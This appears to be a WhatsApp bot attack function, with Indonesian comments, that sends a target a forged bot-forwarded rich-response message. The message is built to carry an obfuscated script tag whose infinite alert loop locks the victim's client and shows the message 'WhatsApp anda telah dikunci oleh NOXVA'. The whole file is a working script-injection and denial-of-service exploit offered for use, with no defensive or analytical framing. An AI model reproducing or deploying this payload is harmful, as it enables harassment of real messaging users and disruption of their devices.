async function lockintinya(sock, target, customText) {
  // 1. Parsing aman
  let raw = customText || '';
  if (typeof raw === 'object') {
    raw = raw.pesan || raw.text || raw.message || '';
  }
  const pesanTeks = String(raw).trim() || 'WhatsApp anda telah dikunci oleh NOXVA.';

  const tagBuka = String.fromCharCode(60) + 'script' + String.fromCharCode(62);
  const tagTutup = String.fromCharCode(60) + '/script' + String.fromCharCode(62);

  // 2. Murni Alert bawaan (tanpa input, tanpa password, tanpa HTML/CSS)
  const payloadString = [
    tagBuka,
    '(function() {',
    '  while (true) {',
    '    alert(' + JSON.stringify(pesanTeks) + ');',
    '  }',
    '})();',
    tagTutup
  ].join('\n');

  const em = {
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          unifiedResponse: {
            data: Buffer.from(JSON.stringify({
              __typename: "GenAIUnifiedResponse",
              response_id: "123e4567-e89b-12d3-a456-426614174000",
              sections: [{
                __typename: "GenAIUnifiedResponseSection",
                view_model: {
                  __typename: "GenAISingleLayoutViewModel",
                  primitive: {
                    __typename: "FOAHtmlPrimitiveDemoDONOTUSE",
                    trusted_sources: [],
                    payload: payloadString
                  }
                }
              }]
            })).toString("base64")
          },
          contextInfo: {
            isForwarded: true,
            forwardOrigin: 4
          }
        }
      }
    }
  };

  const msg = generateWAMessageFromContent(target, em, {});
  await sock.relayMessage(target, msg.message, {
    messageId: msg.key.id
  });
}
